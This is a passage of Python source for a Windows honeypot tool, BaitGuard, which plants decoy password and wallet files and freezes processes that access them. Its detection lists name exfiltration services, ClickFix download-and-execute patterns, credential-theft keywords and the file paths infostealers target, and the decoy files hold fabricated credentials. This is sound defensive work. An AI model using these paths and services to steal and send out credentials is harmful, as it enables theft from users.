"""BaitGuard - places bait files (fake passwords/wallets) and freezes
every program that touches one of them. Normal programs never open these files.

How it works: Windows auditing (event 4663) reports every access to the
baits. BaitGuard subscribes to these events live and suspends the process.

Covered attack paths:
  - Read / copy / upload                   -> read access is reported
  - Move, rename, delete                   -> delete access is reported, bait is placed again
  - Move the bait's folder                 -> delete access on the folder is reported
  - Read after moving, hardlink,           -> file is recognized by its file ID, not only by path
    shadow copy (VSS)
  - Change permissions/owner of the file   -> is reported
  - Turn off auditing, clear the log,      -> event 4719/1102 is reported, self-check every 15 s
    remove bait auditing                      repairs and reports
  - Access while BaitGuard was not running -> reported at startup from the Windows log
Limits: An attacker with admin rights can kill BaitGuard or read the disk raw.
Windows delivers the events with about 1 s delay.

Start:       python baitguard.py            (asks for admin rights)
Remove:      button "Remove baits" or       python baitguard.py --uninstall
Self-test:   python baitguard.py --selftest (no admin, checks only the logic)
"""
import contextlib
import ctypes
import datetime
import hashlib
import json
import os
import queue
import re
import shutil
import subprocess
import sys
import threading
import time
import xml.etree.ElementTree as ET


def _harden_environment():
    """System paths from Windows itself (kernel/HKLM) instead of environment variables. User variables live in
    HKCU\\Environment, every program of the user can set them - and the scheduled task starts BaitGuard
    WITH ADMIN RIGHTS and exactly these variables. A redirected %ProgramFiles% would otherwise run a foreign
    MpCmdRun.exe as admin, %ProgramData% would put the settings at the attacker, PSModulePath would load foreign
    PowerShell modules (known UAC bypass as with "SilentCleanup"/%windir%)."""
    import winreg
    k32 = ctypes.windll.kernel32
    buf = ctypes.create_unicode_buffer(260)
    k32.GetSystemWindowsDirectoryW(buf, 260)
    win = buf.value or "C:\\Windows"
    drive = win[:2]

    def hklm(sub, name, default):
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub, 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                v = str(winreg.QueryValueEx(k, name)[0])
        except OSError:
            return default
        v = re.sub("%systemdrive%", lambda _: drive, v, flags=re.I)
        return re.sub("%systemroot%", lambda _: win, v, flags=re.I)

    cv, pl = r"SOFTWARE\Microsoft\Windows\CurrentVersion", r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList"
    pf = hklm(cv, "ProgramFilesDir", drive + "\\Program Files")
    pf86 = hklm(cv, "ProgramFilesDir (x86)", drive + "\\Program Files (x86)")
    pd = hklm(pl, "ProgramData", drive + "\\ProgramData")
    s32 = os.path.join(win, "System32")
    psm = os.path.join(s32, "WindowsPowerShell", "v1.0", "Modules")
    for k, v in {"SystemRoot": win, "windir": win, "SystemDrive": drive, "ProgramFiles": pf, "ProgramW6432": pf,
                 "ProgramFiles(x86)": pf86, "CommonProgramFiles": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramW6432": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramFiles(x86)": hklm(cv, "CommonFilesDir (x86)", pf86 + "\\Common Files"),
                 "ProgramData": pd, "ALLUSERSPROFILE": pd, "ComSpec": os.path.join(s32, "cmd.exe"),
                 "PSModulePath": os.path.join(pf, "WindowsPowerShell", "Modules") + ";" + psm}.items():
        os.environ[k] = v
    # Windows folder first: netsh/schtasks & co. must not come from a user folder
    first = [s32, win, os.path.join(s32, "Wbem"), os.path.join(s32, "WindowsPowerShell", "v1.0")]
    rest = [p for p in os.environ.get("PATH", "").split(";") if p and os.path.normcase(p) not in map(os.path.normcase, first)]
    os.environ["PATH"] = ";".join(first + rest)
    # User folder from the logon token (HKLM ProfileList), not from %USERPROFILE%
    k32.GetCurrentProcess.restype = ctypes.c_void_p
    tok, size, pb = ctypes.c_void_p(), ctypes.c_ulong(1024), ctypes.create_unicode_buffer(1024)
    if not ctypes.windll.advapi32.OpenProcessToken(ctypes.c_void_p(k32.GetCurrentProcess()), 0x0008, ctypes.byref(tok)):
        return
    try:
        if not ctypes.windll.userenv.GetUserProfileDirectoryW(tok, pb, ctypes.byref(size)) or not pb.value:
            return
    finally:
        k32.CloseHandle(tok)
    prof = pb.value
    inside = lambda p: os.path.normcase(os.path.abspath(p or "")).startswith(os.path.normcase(prof) + "\\")
    os.environ["USERPROFILE"] = prof
    for k, sub in (("APPDATA", "AppData\\Roaming"), ("LOCALAPPDATA", "AppData\\Local"),
                   ("TEMP", "AppData\\Local\\Temp"), ("TMP", "AppData\\Local\\Temp")):
        if not inside(os.environ.get(k)):  # otherwise BaitGuard (admin) places baits/profiles e.g. in C:\Windows
            os.environ[k] = os.path.join(prof, sub)


if os.name == "nt":
    _harden_environment()
SYSTEM32 = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32")


def sysexe(name):
    """Windows program always with full path: never a file of the same name from the current folder."""
    return os.path.join(SYSTEM32, name)


POWERSHELL = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "powershell.exe")


def powershell(script, modules, **kw):
    """Admin PowerShell only with Windows' own modules, loaded by fixed path. Auto-loading is off:
    otherwise a module from Documents\\WindowsPowerShell\\Modules (writable by every program) would win."""
    mdir = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "Modules")
    pre = "$PSModuleAutoLoadingPreference='None';" + "".join(
        f"Import-Module '{os.path.join(mdir, m)}' -ErrorAction Stop;" for m in modules)
    return subprocess.run([POWERSHELL, "-NoProfile", "-NonInteractive", "-Command", pre + script], **kw)


# Program and data live where only admins may write. Otherwise malware without
# admin rights could replace the program that runs with admin rights at startup.
def install_dir(value=None):
    """Install folder: selectable in setup, stored in HKLM (only admins write there); setup locks it
    down. Only a folder named BaitGuard on a drive counts, never a drive root or a network path:
    uninstall deletes this folder."""
    default = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "BaitGuard")
    if value is None:
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, "Software\\BaitGuard", 0,
                                winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                value = winreg.QueryValueEx(k, "InstallDir")[0]
        except OSError:
            return default
    d = os.path.normpath(str(value))
    drive, rest = os.path.splitdrive(d)
    if len(drive) != 2 or not rest.startswith("\\") or os.path.basename(d).lower() != "baitguard":
        return default
    return d


PROGRAM_DIR = install_dir()
APP_DIR = os.path.join(os.environ.get("ProgramData", "C:\\ProgramData"), "BaitGuard")
OLD_APP_DIR = os.path.join(os.environ.get("LOCALAPPDATA", "."), "BaitGuard")
STATE = os.path.join(APP_DIR, "baits.json")
LAST_SEEN = os.path.join(APP_DIR, "last_seen.txt")
LOG = os.path.join(APP_DIR, "events.log")
CLEAN_EXIT = os.path.join(APP_DIR, "clean_exit")
UPDATER_MARK = os.path.join(APP_DIR, "updater_pid")
HEARTBEAT = os.path.join(APP_DIR, "heartbeat")  # running instance ticks here; the per-minute task replaces a suspended one
HEARTBEAT_STALE = 90  # seconds without tick -> instance counts as hung/suspended


def beat():
    try:
        os.utime(HEARTBEAT, None) if os.path.exists(HEARTBEAT) else open(HEARTBEAT, "w").close()
    except OSError:
        pass


def heartbeat_fresh():
    """Is the running instance still ticking? A suspended process no longer ticks."""
    try:
        return time.time() - os.path.getmtime(HEARTBEAT) < HEARTBEAT_STALE
    except OSError:
        return False


def heartbeat_loop():
    while not STOPPING.is_set():
        beat()
        STOPPING.wait(20)


def mark_updater():
    """The updater (admin) registers itself: PID, path, time. Several updates in a row all stay valid (replay!)."""
    keep = []
    try:
        with open(UPDATER_MARK) as f:
            keep = [l for l in f.read().splitlines() if l.count("|") == 2 and time.time() - float(l.rsplit("|", 1)[1]) < 86400]
    except (OSError, ValueError):
        pass
    keep.append(f"{os.getpid()}|{os.path.normcase(sys.executable)}|{time.time():.0f}")
    with open(UPDATER_MARK, "w") as f:
        f.write(chr(10).join(keep[-20:]))


def is_updater(pid, path):
    """True if an updater with exactly this PID AND this path was registered in the last 24 h (folder writable by admins only)."""
    try:
        with open(UPDATER_MARK) as f:
            for l in f.read().splitlines():
                p, exe, t = l.split("|")
                if p == str(pid) and exe == os.path.normcase(path) and time.time() - float(t) < 86400:
                    return True
    except (OSError, ValueError):
        pass
    return False
RETIRED = os.path.join(APP_DIR, "retired.json")  # baits whose folder a real program has taken over
GUARD_LOCK = threading.Lock()
SYSMON_CHANNEL = "Microsoft-Windows-Sysmon/Operational"
DEFENDER_CHANNEL = "Microsoft-Windows-Windows Defender/Operational"
DEFENDER_PROVIDER = "Microsoft-Windows-Windows Defender"
OWN_EXE = os.path.join(PROGRAM_DIR, "BaitGuard.exe").lower()
MPCMDRUN = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "Windows Defender", "MpCmdRun.exe")
OWN_AUDIT_CHANGES = []  # UTC times at which BaitGuard itself set auditpol (-> no 4719 alarm)
# Process rights that allow killing, suspending or injecting code into BaitGuard
PROC_TERMINATE, PROC_CREATE_THREAD, PROC_VM_WRITE, PROC_SUSPEND_RESUME = 0x1, 0x2, 0x20, 0x800
DANGEROUS_PROC_ACCESS = PROC_TERMINATE | PROC_CREATE_THREAD | PROC_VM_WRITE | PROC_SUSPEND_RESUME
FROZEN = {}  # pid -> start time; processes frozen by us
FROZEN_THREADS = {}  # pid -> thread IDs at freeze time
DROPPERS = {}  # pid -> [pid, ...] co-frozen launcher programs (go along with "Resume"/"Kill")
STOPPING = threading.Event()
# Audit subcategory "File System" by GUID, because the name differs on German Windows.
FILE_SYSTEM_AUDIT = "{0CCE921D-69AE-11D9-BED3-505054503030}"
NS = {"e": "http://schemas.microsoft.com/win/2004/08/events/event"}

READ_DATA, WRITE_DATA, APPEND_DATA = 0x1, 0x2, 0x4
DELETE, WRITE_DAC, WRITE_OWNER = 0x10000, 0x40000, 0x80000
FILE_AUDIT = READ_DATA | WRITE_DATA | APPEND_DATA | DELETE | WRITE_DAC | WRITE_OWNER
DELETE_CHILD = 0x40
DIR_AUDIT = DELETE | DELETE_CHILD | WRITE_DAC | WRITE_OWNER  # no listing: Explorer does that constantly
CHECK_SECONDS = 15

# Windows' own readers (Defender scan, search indexer). Trusted only if they also live in the system folder,
# otherwise malware could simply call itself "msmpeng.exe".
SYSTEM_DIRS = {"c:\\windows", "c:\\windows\\system32", "c:\\windows\\syswow64",  # only admins write here
               "c:\\windows\\system32\\wbem"}  # WmiPrvSE reads disk info for hardware tools
DEFENDER_DIRS = ("c:\\programdata\\microsoft\\windows defender\\platform\\",
                 "c:\\program files\\windows defender\\")
# Installed programs and Windows apps (SearchHost, Widgets): only admins/TrustedInstaller write there
ADMIN_PREFIXES = ("c:\\program files\\", "c:\\program files (x86)\\", "c:\\windows\\systemapps\\")
WIN_PREFIX = "c:\\windows\\"  # only TrustedInstaller writes to SystemApps: the location is enough there
# Signed programs that read their own password/cookie store; any other signed one = warning
STORE_OWNERS = {"Chrome": {"chrome.exe"}, "Edge": {"msedge.exe"}, "Brave": {"brave.exe"},
                "Discord": {"discord.exe"}, "Telegram": {"telegram.exe"}, "Steam": {"steam.exe"},
                "Roblox": {"robloxplayerbeta.exe", "robloxstudiobeta.exe", "robloxplayerlauncher.exe",
                           "robloxcrashhandler.exe"},
                "Minecraft": {"minecraft.exe", "minecraftlauncher.exe"}}
TRUSTED_NAMES = {"msmpeng.exe", "mpdefendercoreservice.exe", "nissrv.exe", "mssense.exe",
                 "searchindexer.exe", "searchprotocolhost.exe", "searchfilterhost.exe"}
# Freezing these processes would cripple Windows: only warn.
NEVER_FREEZE = {"explorer.exe", "csrss.exe", "lsass.exe", "services.exe", "smss.exe",
                "wininit.exe", "winlogon.exe", "svchost.exe", "dwm.exe"}
# Signed, but run arbitrary foreign code (scripts): signature means nothing -> freeze anyway.
SCRIPT_HOSTS = {"powershell.exe", "pwsh.exe", "powershell_ise.exe", "cmd.exe", "wscript.exe", "cscript.exe",
                "mshta.exe", "rundll32.exe", "regsvr32.exe", "msbuild.exe", "installutil.exe", "regasm.exe",
                "regsvcs.exe", "wmic.exe", "certutil.exe", "bitsadmin.exe", "curl.exe", "conhost.exe",
                "python.exe", "pythonw.exe", "py.exe", "pyw.exe", "node.exe", "java.exe", "javaw.exe",
                "autohotkey.exe", "autohotkey64.exe", "autoit3.exe", "autoit3_x64.exe", "msiexec.exe",
                # signed Windows tools abused by attackers (LOLBAS): pack, inject, execute
                "tar.exe", "mavinject.exe", "ttdinject.exe", "tttracer.exe", "scriptrunner.exe",
                "syncappvpublishingserver.exe", "sudo.exe", "wuauclt.exe", "sdbinst.exe", "edit.exe"}
PS_CHANNEL = "Microsoft-Windows-PowerShell/Operational"
PROGRAM_DIRS = [os.environ.get("ProgramFiles", "C:\\Program Files"),
                os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)")]
STORES = os.path.join(APP_DIR, "stores.json")  # real password stores on which BaitGuard has set a SACL
STORE_ERRORS = set()
FULL_SCAN = {"checked": 0.0, "last": None, "running": False}
SETTINGS_FILE = os.path.join(APP_DIR, "settings.json")  # lives in the locked data folder: only admins change it
DEFAULT_SETTINGS = {"reaction": "freeze", "block_internet": True, "guard_stores": True, "guard_clipboard": True,
                    "guard_autostart": True, "guard_dns": True, "guard_powershell": True, "full_scan": True,
                    "full_scan_days": 30, "log_info": True, "weekly_report": False, "quarantine": True,
                    "guard_ransom": True, "language": "auto"}
REACTIONS = ("freeze", "kill", "warn")
LANGS = ("auto", "de", "en", "es", "fr", "it", "nl", "pt", "pl", "tr", "ru")  # auto = Windows language
SCAN_DAYS = (7, 14, 30)
SETTINGS = dict(DEFAULT_SETTINGS)
VERSION = "1.0.5"  # must match the git tag (v1.0.0)
GITHUB_REPO = "socialtommy/BaitGuard"  # "owner/BaitGuard" - fill in after upload, otherwise update via the local script
QUARANTINE_DIR = os.path.join(APP_DIR, "quarantine")  # locked data folder: admins only
QUARANTINE = os.path.join(APP_DIR, "quarantine.json")
# Ransomware behavior (Sysmon 11/26): this many hits in this many seconds -> freeze
RANSOM_LIMIT, RANSOM_WINDOW = 15, 20
USER_DIRS = ("\\documents\\", "\\pictures\\", "\\desktop\\", "\\videos\\", "\\music\\",
             "\\dokumente\\", "\\bilder\\")  # OneDrive names its folders in German
DOC_EXT = (".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".csv", ".rtf", ".odt", ".ods",
           ".jpg", ".jpeg", ".png", ".heic", ".psd", ".mp4", ".mov", ".zip", ".7z", ".rar")
DOWNLOAD_EXT = (".crdownload", ".part", ".partial", ".download", ".tmp")
ALLOWED = os.path.join(APP_DIR, "allowed.json")  # "Always allow": [{"path", "sha256"}], only admins change it
_HASHES = {}  # (path, size, mtime) -> SHA-256
# harmless warnings: Windows notification instead of a window, shield stays green
TOAST_ACTIONS = ("nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)")
WEEKLY = os.path.join(APP_DIR, "weekly.txt")  # time of the last weekly report
UI_FILE = os.path.join(getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__))), "ui", "dashboard.html")
# "Run" dialog/Explorer starts a script program with download/hidden code = typical ClickFix command
CLICKFIX_HOSTS = {"powershell.exe", "pwsh.exe", "mshta.exe", "cmd.exe", "wscript.exe", "cscript.exe", "rundll32.exe",
                  "msiexec.exe", "curl.exe", "certutil.exe", "bitsadmin.exe", "regsvr32.exe", "conhost.exe"}
CLICKFIX_RE = re.compile(r"\bhttps?:|\s-enc|frombase64string|\biex\b|invoke-expression|downloadstring"
                         r"|\s-w(?:indowstyle)?\s+hidden", re.I)
PS_CRED = ("login data", "local state", "network\\cookies", "leveldb", "telegram desktop", "cryptunprotectdata",
           "protecteddata]::unprotect", "encrypted_key", "wallet.dat", "roblosecurity")
PS_EXFIL = ("api.telegram.org", "discord.com/api/webhooks", "discordapp.com/api/webhooks", "uploadfile", "uploaddata",
            "uploadstring", "invoke-restmethod", "invoke-webrequest", "net.webclient", "pastebin.com", "transfer.sh",
            "gofile.io", "catbox.moe", "webhook.site")
# Games/tools often query their own IP: too weak a signal to freeze, log only
IP_LOOKUP = ("ip-api.com", "ipinfo.io", "api.ipify.org", "icanhazip.com", "ipwho.is")

FAKE_PASSWORDS = """Meine Passwoerter (NICHT LOESCHEN)
=================================
Google:   max.mustermann.privat@gmail.com / Sonne2019!kaffee
Amazon:   max.mustermann.privat@gmail.com / Amz#88412kd
Sparkasse Online-Banking: Anmeldename 4471920833 / PIN 58213
PayPal:   max.mustermann.privat@gmail.com / Pp_Sommer!2024
Binance:  maxm_trades / Bn9!xQ2lw#7
Seed (Ledger Backup): ladder piano orbit fringe usual tackle mercy shadow cliff ozone garlic remind
"""

CUSTOM = os.path.join(APP_DIR, "custom_baits.json")  # user-created baits: [{"path", "kind"}], only admins change it
MAX_CUSTOM = 30
# No images/PDFs/Office: Explorer reads their content for thumbnails and would trigger an alarm.
BAIT_EXT = (".txt", ".csv", ".kdbx", ".dat", ".json", ".key", ".wallet", ".seco", ".ini", ".xml", ".log", ".bak")
_RESERVED = {"CON", "PRN", "AUX", "NUL"} | {f"{p}{i}" for p in ("COM", "LPT") for i in range(1, 10)}


def _hex4():
    return os.urandom(2).hex()


BAIT_KINDS = {  # kind -> (default file name, content)
    "passwords": ("Passwoerter.txt", lambda: FAKE_PASSWORDS.encode("utf-8")),
    "codes": ("2FA-Backup-Codes.txt", lambda: ("Google 2FA Backup-Codes\n" + "\n".join(
        f"{_hex4()} {_hex4()}" for _ in range(10))).encode()),
    "seed": ("wallet-seed.txt", lambda: b"MetaMask Seed - NICHT TEILEN\nmarble tiger elbow crush absent vintage hover "
                                        b"rail exotic gossip lumber spoon"),
    "bank": ("!Kontoauszuege_2025.csv", lambda: ("Datum;Buchungstext;Betrag;Saldo\n" + "\n".join(
        f"{d:02d}.03.2025;Lastschrift {os.urandom(3).hex().upper()};-{int.from_bytes(os.urandom(2), 'big') % 900 + 10},"
        f"{int.from_bytes(os.urandom(1), 'big') % 100:02d};" for d in range(1, 29))).encode("utf-8")),
    "keepass": ("!Passwoerter.kdbx", lambda: b"\x03\xd9\xa2\x9a\x67\xfb\x4b\xb5\x01\x00\x04\x00" + os.urandom(4084)),
    "wallet": ("wallet.dat", lambda: b"\x00\x00\x00\x00\x01\x00\x00\x00" + os.urandom(4088)),
}


def bait_kind(path):
    """Kind of a bait without a program folder (Desktop/Documents/custom), else None."""
    for c in load_json(CUSTOM, []):
        if isinstance(c, dict) and c.get("path") == path and c.get("kind") in BAIT_KINDS:
            return c["kind"]
    name = os.path.basename(path)
    return next((k for k, (n, _) in BAIT_KINDS.items() if n == name), None)


def in_profile(path, profile=None):
    profile = profile or os.environ.get("USERPROFILE", "")
    if not profile:
        return False
    profile = os.path.normcase(os.path.abspath(profile))
    return os.path.normcase(os.path.abspath(path)).startswith(profile + "\\")


def custom_bait_problem(folder, name, kind, count, profile=None):
    """Error code for a new custom bait, "" = ok. Name comes from the window: untrusted."""
    if kind not in BAIT_KINDS or count >= MAX_CUSTOM:
        return "limit" if kind in BAIT_KINDS else "name"
    if (not isinstance(name, str) or not re.fullmatch(r'[^\\/:*?"<>|\x00-\x1f]{1,80}', name)
            or name.endswith((".", " ")) or name.split(".")[0].upper().strip() in _RESERVED
            or not name.lower().endswith(BAIT_EXT)):
        return "name"
    folder = os.path.abspath(folder or "")
    if len(os.path.join(folder, name)) >= 250:  # without "LongPathsEnabled" Windows fails from 260 characters
        return "folder"
    # Only in the user's own folder; OneDrive would sync (= read) the bait -> false alarm
    if not os.path.isdir(folder) or not in_profile(os.path.join(folder, name), profile) or "onedrive" in folder.lower():
        return "folder"
    d = folder
    while in_profile(d, profile):  # a junction in the path could redirect BaitGuard (admin) to C:\Windows
        if is_reparse(d):
            return "link"
        d = os.path.dirname(d)
    if os.path.lexists(os.path.join(folder, name)):
        return "exists"  # never overwrite a real file
    return ""


def custom_baits():
    """Custom baits from the file - every path is checked again (the file could be tampered with):
    only in the user folder, safe extension, no shell special characters."""
    return [c for c in load_json(CUSTOM, []) if isinstance(c, dict) and c.get("kind") in BAIT_KINDS
            and isinstance(c.get("path"), str) and in_profile(c["path"])
            and c["path"].lower().endswith(BAIT_EXT) and not re.search(r'[&|<>^"%\r\n]', c["path"])]


def add_custom_bait(folder, name, kind, replaces=None):
    """replaces: custom bait that is being moved (does not count twice against the limit)."""
    custom = custom_baits()
    count = len(custom) - any(c["path"] == replaces for c in custom)
    err = custom_bait_problem(folder, name, kind, count)
    if not err:
        path = os.path.join(os.path.abspath(folder), name)
        save_json(CUSTOM, custom + [{"path": path, "kind": kind}])
        retired = load_json(RETIRED, [])
        if path in retired:
            save_json(RETIRED, [r for r in retired if r != path])
        log(f"Eigener Koeder angelegt: {path}")
    return err


def delete_bait(path):
    """Remove a bait. Default baits go on the "do not place again" list."""
    state = load_state()
    entry = next((x for x in state if x.get("path") == path), None)
    if not entry:
        return "gone"
    if any(is_reparse(x) for x in bait_chain(path, entry.get("root"))):
        return "link"
    custom = custom_baits()
    rest = [c for c in custom if c["path"] != path]
    if len(rest) != len(custom):
        save_json(CUSTOM, rest)
    else:
        save_json(RETIRED, sorted(set(load_json(RETIRED, [])) | {path}))
    remove_bait(path, entry.get("root"))
    save_state([x for x in state if x.get("path") != path])
    log(f"Koeder vom Benutzer entfernt: {path}")
    return ""


def move_bait(path, folder):
    entry = next((x for x in load_state() if x.get("path") == path), None)
    kind = bait_kind(path) if entry and not entry.get("root") else None
    if not kind:
        return "fixed" if entry else "gone"  # baits in program folders (wallets, browsers) stay where thieves look
    name = os.path.basename(path)
    custom = custom_baits()
    err = custom_bait_problem(folder, name, kind, len(custom) - any(c["path"] == path for c in custom))
    return err or delete_bait(path) or add_custom_bait(folder, name, kind)


def log(line):
    if not SETTINGS["log_info"] and line.startswith(("Info:", "INFO:")):
        return
    os.makedirs(APP_DIR, exist_ok=True)
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(f"{datetime.datetime.now():%Y-%m-%d %H:%M:%S}  {line}\n")


# ---------------------------------------------------------------- pure logic (testable)

def parse_event(xml_text):
    """Security/Sysmon event XML -> dict(id, provider, object, pid, process, mask, failed, time, data)."""
    root = ET.fromstring(xml_text)
    data = {d.get("Name"): (d.text or "") for d in root.iterfind(".//e:EventData/e:Data", NS)}
    eid = root.find(".//e:System/e:EventID", NS)
    prov = root.find(".//e:System/e:Provider", NS)
    kw = root.find(".//e:System/e:Keywords", NS)
    # Keyword bit "Audit Failure": access was denied (bait is locked)
    failed = kw is not None and bool(int(kw.text or "0", 16) & 0x10000000000000)
    pid_text = data.get("ProcessId") or data.get("SourceProcessId") or ""
    t = root.find(".//e:System/e:TimeCreated", NS)
    when = None
    if t is not None and t.get("SystemTime"):
        stamp = t.get("SystemTime").rstrip("Z")
        if "." in stamp:  # Windows delivers 7 decimal places, Python 3.10 handles max. 6
            head, frac = stamp.split(".")
            stamp = f"{head}.{frac[:6]}"
        when = datetime.datetime.fromisoformat(stamp).replace(tzinfo=datetime.timezone.utc)
    return {"id": int(eid.text) if eid is not None else 0,
            "provider": prov.get("Name", "") if prov is not None else "",
            "object": data.get("ObjectName", ""), "pid": int(pid_text, 0) if pid_text else 0,
            "process": data.get("ProcessName") or data.get("Image") or data.get("SourceImage") or "",
            "mask": int(data.get("AccessMask") or "0", 0), "failed": failed, "time": when, "data": data}


def describe_mask(mask):
    if mask & DELETE:
        return "verschoben/umbenannt/geloescht"
    if mask & (WRITE_DAC | WRITE_OWNER):
        return "Rechte/Besitzer geaendert"
    if mask & (WRITE_DATA | APPEND_DATA) and not mask & READ_DATA:
        return "veraendert/ueberschrieben"
    return "gelesen"


ACCESS_TEXT = {  # readable sentence per access type: (blocked, got through)
    "gelesen": ("wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen", "hat die Datei gelesen"),
    "veraendert/ueberschrieben": ("wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert",
                                  "hat die Datei geändert"),
    "verschoben/umbenannt/geloescht": ("wollte die Datei umbenennen, verschieben oder löschen – Windows hat es "
                                       "blockiert, die Datei ist unverändert", "hat die Datei umbenannt, verschoben oder gelöscht"),
    "Rechte/Besitzer geaendert": ("wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert",
                                  "hat die Zugriffsrechte der Datei geändert"),
}


def access_text(mask, failed):
    return ACCESS_TEXT[describe_mask(mask)][0 if failed else 1]


def in_system_dir(path):
    """Does the program live directly in a folder that only admins may write to?
    (Subfolders like C:\\Windows\\Temp or System32\\Tasks are writable by everyone.)"""
    p = (path or "").lower()
    return os.path.dirname(p) in SYSTEM_DIRS or p.startswith(DEFENDER_DIRS)


class _GUID(ctypes.Structure):
    _fields_ = [("d1", ctypes.c_uint32), ("d2", ctypes.c_uint16), ("d3", ctypes.c_uint16),
                ("d4", ctypes.c_ubyte * 8)]


class _WTFileInfo(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("path", ctypes.c_wchar_p), ("hFile", ctypes.c_void_p),
                ("known", ctypes.c_void_p)]


class _WTData(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("policy", ctypes.c_void_p), ("sip", ctypes.c_void_p),
                ("ui", ctypes.c_uint32), ("revocation", ctypes.c_uint32), ("union", ctypes.c_uint32),
                ("file", ctypes.POINTER(_WTFileInfo)), ("state_action", ctypes.c_uint32),
                ("state", ctypes.c_void_p), ("url", ctypes.c_wchar_p), ("prov_flags", ctypes.c_uint32),
                ("ui_context", ctypes.c_uint32), ("sig_settings", ctypes.c_void_p)]


_SIGNED = {}


def is_signed(path):
    """Valid embedded Authenticode signature (WinVerifyTrust, offline, milliseconds)?
    shortcut: catalog-signed Windows files count as unsigned; they do not touch baits."""
    if not path or not os.path.isfile(path):
        return False
    key = (path.lower(), os.path.getmtime(path), os.path.getsize(path))  # replaced (even with faked timestamp) -> check again
    if key not in _SIGNED:
        action = _GUID(0x00AAC56B, 0xCD44, 0x11D0, (ctypes.c_ubyte * 8)(0x8C, 0xC2, 0x00, 0xC0, 0x4F, 0xC2, 0x95, 0xEE))
        fi = _WTFileInfo(ctypes.sizeof(_WTFileInfo), path, None, None)
        data = _WTData(cbStruct=ctypes.sizeof(_WTData), ui=2, union=1, file=ctypes.pointer(fi), state_action=1,
                       prov_flags=0x1000)  # 2 = no UI, 1 = file, 1 = verify, 0x1000 = no internet
        wvt = ctypes.windll.wintrust.WinVerifyTrust
        wvt.argtypes = [ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.POINTER(_WTData)]
        wvt.restype = ctypes.c_long
        ok = wvt(None, ctypes.byref(action), ctypes.byref(data)) == 0
        data.state_action = 2  # release verify data
        wvt(None, ctypes.byref(action), ctypes.byref(data))
        _SIGNED[key] = ok
    return _SIGNED[key]


def classify(process_path, pid, own_pid):
    """'ignore' | 'alert' | 'signed' | 'freeze'"""
    p = (process_path or "").lower()
    name = os.path.basename(p)
    if pid == 0 or pid == own_pid or p == OWN_EXE:  # also earlier BaitGuard instances
        return "ignore"
    if pid == 4:  # kernel, e.g. access via a network share: cannot be frozen
        return "alert"
    if name in TRUSTED_NAMES and in_system_dir(p):
        return "ignore"
    if name in NEVER_FREEZE and os.path.dirname(p) in SYSTEM_DIRS:
        return "alert"
    if name not in SCRIPT_HOSTS and is_signed(process_path):
        return "signed"  # verified app (Roblox, Discord, Steam ...): only warn
    return "freeze"


def bait_specs(appdata, localappdata, desktop, documents=None):
    """(file path, root folder created only by us or None, content in bytes)"""
    rnd = os.urandom
    specs = [
        (os.path.join(appdata, "Electrum", "wallets", "default_wallet"), os.path.join(appdata, "Electrum"),
         json.dumps({"wallet_type": "standard", "seed_version": 52, "use_encryption": True,
                     "keystore": {"type": "bip32", "xpub": "zpub6r" + rnd(40).hex()}}).encode()),
        (os.path.join(appdata, "Exodus", "exodus.wallet", "seed.seco"), os.path.join(appdata, "Exodus"),
         b"SECO" + rnd(1020)),
        (os.path.join(appdata, "Bitcoin", "wallet.dat"), os.path.join(appdata, "Bitcoin"),
         b"\x00\x00\x00\x00\x01\x00\x00\x00" + rnd(4088)),
        (os.path.join(localappdata, "Chromium", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "Chromium"), b"SQLite format 3\x00" + rnd(8176)),
        # more typical infostealer targets (each only if the real program is not installed)
        (os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "BraveSoftware"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "Opera Software", "Opera Stable", "Login Data"),
         os.path.join(appdata, "Opera Software"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(localappdata, "Yandex", "YandexBrowser", "User Data", "Default", "Ya Passman Data"),
         os.path.join(localappdata, "Yandex"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "discord", "Local Storage", "leveldb", "000005.ldb"),
         os.path.join(appdata, "discord"), b"_https://discord.com\x00\x01token\"" + rnd(24).hex().encode() + b"\""),
        (os.path.join(appdata, "Telegram Desktop", "tdata", "key_datas"),
         os.path.join(appdata, "Telegram Desktop"), b"TDF$" + rnd(508)),
        (os.path.join(appdata, "atomic", "Local Storage", "leveldb", "000003.log"),
         os.path.join(appdata, "atomic"), rnd(2048)),
        (os.path.join(appdata, "Ethereum", "keystore", "UTC--2024-03-11T09-14-55.123Z--8f3a91c2d7e04b5a6c1e9d02f4b7a83c55e1d9a0"),
         os.path.join(appdata, "Ethereum"),
         json.dumps({"version": 3, "crypto": {"cipher": "aes-128-ctr", "ciphertext": rnd(32).hex()}}).encode()),
        (os.path.join(appdata, "FileZilla", "sitemanager.xml"), os.path.join(appdata, "FileZilla"),
         b'<?xml version="1.0"?><FileZilla3><Servers><Server><Host>ftp.mustermann-webspace.de</Host>'
         b'<User>admin</User><Pass encoding="base64">U29tbWVyMjAyNCE=</Pass></Server></Servers></FileZilla3>'),
    ]
